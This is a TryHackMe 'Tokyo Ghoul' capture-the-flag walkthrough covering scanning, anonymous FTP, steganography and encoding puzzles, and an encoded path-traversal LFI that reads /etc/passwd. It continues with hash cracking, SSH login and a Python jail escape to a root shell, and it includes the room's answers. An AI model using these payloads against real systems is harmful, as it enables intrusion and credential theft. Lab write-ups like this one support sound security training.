# Tokyo Ghoul – TryHackMe Walkthrough (Simplified)

**Level:** Medium
**Room:** Tokyo Ghoul (TryHackMe)
**Credit:** devalfo (room creator), rockyou.txt (wordlist)

---

## Methodology
- Network Scanning (Nmap)
- Enumeration (HTTP, FTP, source code, strings, steghide, morse, hex, base64, dirb)
- Exploitation (Local File Inclusion → hash crack → SSH)
- Privilege Escalation (Python jail escape → root)

---

## Task 1 – About the Room
1. Read the room info. *(no answer needed)*
2. Deploy the machine. *(no answer needed)*

---

## Step 1: Scan the Target

Run Nmap to find open ports and services.

```
nmap -sC -sV <TARGET_IP>
```

![img](https://1.bp.blogspot.com/-sEB1ZUFa5hA/YHF4Y416-aI/AAAAAAAAvT0/Q0uWAoBZ3C80lbLylppXVDLvIBd2KS1OwCLcBGAsYHQ/s16000/1.png)

**Found:**
- Port 21 – FTP (anonymous login allowed)
- Port 22 – SSH
- Port 80 – HTTP

### Task 2 – Where Am I?
1. Scan all ports. *(no answer needed)*
2. How many ports open? **3**
3. What OS? **Ubuntu**

---

## Step 2: Check the Website

```
http://<TARGET_IP>/
```

![img](https://1.bp.blogspot.com/-f79yz_lzeII/YHF4hevyOVI/AAAAAAAAvT4/7jLdRteIw-AX7B90USpvQkLRaPyLfIPIgCLcBGAsYHQ/s16000/2.png)

The page tells a story (Kaneki, Rize, Jason). These names may become usernames or folder names later. A link says **"Can you help him escape?"** → goes to `jasonroom.html`.

---

## Step 3: Check Page Source

```
view-source:http://<TARGET_IP>/jasonroom.html
```

<img width="597" height="432" alt="4" src="https://github.com/user-attachments/assets/11e1b570-5842-4307-81c0-e63fe1ad4780" />


A hidden comment says: wear a mask to look **anonymous**, and check the **FTP room**.

### Task 3 – Planning to Escape
1. Where did you find the hint note? **jasonroom.html**

---

## Step 4: Log Into FTP

Anonymous login is allowed.

```
ftp <TARGET_IP>
anonymous
ls
cd need_Help?
ls
get Aogiri_tree.txt
cd Talk_with_me
ls
get need_to_talk
get rize_and_kaneki.jpg
```

![img](https://1.bp.blogspot.com/--gf7SBGyhjU/YHF4xCk9p0I/AAAAAAAAvUM/XwqSOdtblkc17DubVRhfghk6_GGtomSsACLcBGAsYHQ/s16000/5.png)

Files found:
- `Aogiri_tree.txt` – a message about "kagune"
- `need_to_talk` – an executable
- `rize_and_kaneki.jpg` – an image (likely hides a file)

```
cat Aogiri_tree.txt
```

![img](https://1.bp.blogspot.com/-nOPta4bfgng/YHF43Cmq3NI/AAAAAAAAvUU/RkYtD__hiCg_z5u4mLicrLgD7WuWf2r7ACLcBGAsYHQ/s16000/6.png)

---

## Step 5: Find the Hidden Password

The image is likely hidden with **steghide**, which needs a password. Run the executable for clues.

```
chmod 777 need_to_talk
./need_to_talk
```

![img](https://1.bp.blogspot.com/-csBrFim5Hu0/YHF5CJ1aKuI/AAAAAAAAvUk/9IKYmvcYRP4FgNtebFyczR03DR8_hCq2wCLcBGAsYHQ/s16000/8.png)

It asks for a keyword. A wrong guess hints: "look inside me" → use `strings`.

```
strings need_to_talk
```

![img](https://1.bp.blogspot.com/-TgiWzgi9TuU/YHF5HAmrLJI/AAAAAAAAvUo/7R4Pj-KHw1MEJsLDgUtks3xKTTDdBpu9QCLcBGAsYHQ/s16000/9.png)

Found the word **kamishiro** inside the binary.

### Task 4 – What Is Rize Trying to Say? (part 1)
1. Hidden message meaning — answered in Step 7 below.

Run the program again, enter `kamishiro`:

```
./need_to_talk
```

![img](https://1.bp.blogspot.com/-tSxw8rf1x5k/YHF5L0t4a2I/AAAAAAAAvUw/6zrqVDcz_AA8SWgKZ6skHAprdrmWGA4zQCLcBGAsYHQ/s16000/10.png)

It replies **You_found_1t** → this is the steghide password.

---

## Step 6: Extract Hidden File from Image

```
steghide extract -sf rize_and_kaneki.jpg
cat yougotme.txt
```

![img](https://1.bp.blogspot.com/-mEln0Ppy5no/YHF5QIIgmVI/AAAAAAAAvU0/pWfn08SLKLU18IReQLdUKfO0_U2sorOkACLcBGAsYHQ/s16000/11.png)

The file contains **Morse code**.

---

## Step 7: Decode the Clues (Morse → Hex → Base64)

1. Decode the Morse code (any online Morse decoder).

![img](https://1.bp.blogspot.com/-MH3MHwEP5F4/YHF5U-otMBI/AAAAAAAAvU8/cE-e80H16gAeCGwquqGn6SRdBvuQPj8qgCLcBGAsYHQ/s16000/12.png)

2. That string is Hex — convert Hex to text (any ASCII-to-Hex tool).

![img](https://1.bp.blogspot.com/-DqO46ZtYzgA/YHF5Zc_Th7I/AAAAAAAAvVA/mlZUhGxdWogFbJHWVLnGih7o_2OXJgEPwCLcBGAsYHQ/s16000/13.png)

3. The result ends in `==`, so it's **Base64**. Decode it.

![img](https://1.bp.blogspot.com/-h7SrCkZmMXY/YHF5e27c7II/AAAAAAAAvVI/i9JoMsmFvYIyMrcKsic7Hz-Yjx2w2moJQCLcBGAsYHQ/s16000/14.png)

Final result: a hidden directory name → **d1r3c70ry_center**

### Task 4 (continued)
1. What does the message mean? **d1r3c70ry_center**
2. Find the weakness (scan it). *(no answer needed — done with dirb below)*
3. What did you find? Crack it. *(no answer needed — done in Step 11)*

---

## Step 8: Browse the Hidden Directory

```
http://<TARGET_IP>/d1r3c70ry_center/
```

![img](https://1.bp.blogspot.com/-gN5CHgmvNfs/YHF5jPLwyGI/AAAAAAAAvVQ/fcZxoM-P05YWvuo10avfYaRvW5uZyRw7wCLcBGAsYHQ/s16000/15.png)

The page says "scan me" — so run a directory brute-force scan.

```
dirb http://<TARGET_IP>/d1r3c70ry_center/
```

![img](https://1.bp.blogspot.com/-YbTAqNcMuTo/YHF5oTGvanI/AAAAAAAAvVY/T-E6Wv5emisiC5uoBiIb5Mx7T4om6UzsACLcBGAsYHQ/s16000/16.1.png)

Found a new folder: `/claim/`

---

## Step 9: Find the LFI (Local File Inclusion) Bug

```
http://<TARGET_IP>/d1r3c70ry_center/claim/
```

![img](https://1.bp.blogspot.com/-jJ9a-hLCTMs/YHF5wi4KR9I/AAAAAAAAvVg/MHaYlUyD-nIedhhCiwVlCwN6RdzcrPzqACLcBGAsYHQ/s16000/16.png)

Clicking Yes/No loads a GIF through a `view` parameter:

```
http://<TARGET_IP>/d1r3c70ry_center/claim/index.php?view=flower.gif
```

This parameter can be abused for **Local File Inclusion (LFI)**.

---

## Step 10: Exploit the LFI

Simple path traversal is blocked:

```
http://<TARGET_IP>/d1r3c70ry_center/claim/index.php?view=../../../../etc/passwd
```

![SS: Blocked message "no no no silly don't do that"](screenshot-placeholder-16.png)

URL-encode the traversal to bypass the filter:

```
http://<TARGET_IP>/d1r3c70ry_center/claim/index.php?view=%2F%2E%2E%2F%2E%2E%2F%2E%2E%2Fetc%2Fpasswd
```

![img](https://1.bp.blogspot.com/-3tTqPUIxaMk/YHF57BdeVjI/AAAAAAAAvVs/UUg6YxbCBBAv11drr-FKu95IIZVebpaFgCLcBGAsYHQ/s16000/18.png)

This leaks `/etc/passwd`, which includes a **password hash** for user **kamishiro**.

### Task 4 (continued)
4. Rize username? **kamishiro**

---

## Step 11: Crack the Password Hash

Save the hash to a file, crack it with John the Ripper.

```
nano hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![img](https://1.bp.blogspot.com/-sLreGn2JBFw/YHF6IM9wHQI/AAAAAAAAvV4/7b7o3Ait4EkhaARvp8awhdfvRZALMborACLcBGAsYHQ/s16000/20.png)

Cracked password: **password123**

### Task 4 (continued)
5. Rize password? **password123**

---

## Step 12: Log In and Get the User Flag

```
ssh kamishiro@<TARGET_IP>
ls
cat user.txt
```

![img](https://1.bp.blogspot.com/-MxN8NZrXxa4/YHF6QatEgmI/AAAAAAAAvWA/BEbOQOM3sscvwWDmOaFQq9GA1X1EFqCQQCLcBGAsYHQ/s16000/21.png)

### Task 5 – Fight Jason
1. **user.txt** found ✅

---

## Step 13: Check for Root Access

```
sudo -l
```

![img](https://1.bp.blogspot.com/-xxroiTDHOnw/YHF6U0MHwVI/AAAAAAAAvWI/2pdGzxwd8AM8RI2YZF-0Eb1762iOGOCOgCLcBGAsYHQ/s16000/22.png)

The user can run `jail.py` as root, no password needed.

```
cat jail.py
```

![img](https://1.bp.blogspot.com/-UlE1n3usWg8/YHF6YEaf_6I/AAAAAAAAvWM/OhCE-vQ35rgnKzujXTcqnTBp6Y_IqSz1gCLcBGAsYHQ/s16000/23.png)

The script blocks keywords: `eval`, `exec`, `import`, `open`, `os`, `read`, `system`, `write`. It's a **Python jail**.

---

## Step 14: Escape the Python Jail

Python's `__builtins__` trick avoids the blocked keywords and still runs a command.

```
sudo /usr/bin/python3 /home/kamishiro/jail.py
```

At the prompt, type:

```
__builtins__.__dict__['__IMPORT__'.lower()]('OS'.lower()).__dict__['SYSTEM'.lower()]('/bin/bash')
```

![img](https://1.bp.blogspot.com/-HE6SiyB5PaE/YHF6cMNy-gI/AAAAAAAAvWQ/pUyyCr70T1UMWp06ORyPeXjcjV_nlroqgCLcBGAsYHQ/s16000/24.png)

This gives a **root shell**.

### Why it works (simple version)

A basic filter/blacklist might check your input for words like `import`, `os`, or `system`—or block dot-access tricks. Using `.__dict__` grabs functions by name from a dictionary instead, and writing `'__IMPORT__'`, `'OS'`, and `'SYSTEM'` with `.lower()` hides those words from simple text checks while turning them back into normal lowercase right when Python runs them.

### Without `.lower()`

Python

```python
__builtins__.__dict__['__import__']('os').__dict__['system']('/bin/bash')
```

It does the exact same thing: looks up `__import__` in builtins, loads `os`, looks up `system` in `os`, and runs `/bin/bash`.

---

## Step 15: Get the Root Flag

```
id
cd /root
ls
cat root.txt
```

![SS: root.txt content](screenshot-placeholder-23.png)

### Task 5 (continued)
2. **root.txt** found ✅

---

## Task 6 – Special Thanks
1. Room completed! 🎉

---

## Quick Answer Summary

| Task | Question | Answer |
|---|---|---|
| 2 | Open ports | 3 |
| 2 | OS | Ubuntu |
| 3 | Where was the hint note found? | jasonroom.html |
| 4 | Hidden message | d1r3c70ry_center |
| 4 | Key for Rize executable | kamishiro |
| 4 | Rize username | kamishiro |
| 4 | Rize password | password123 |
| 5 | User flag | user.txt |
| 5 | Root flag | root.txt |

---

**Original author:** Pavandeep Singh (Hacking Articles)
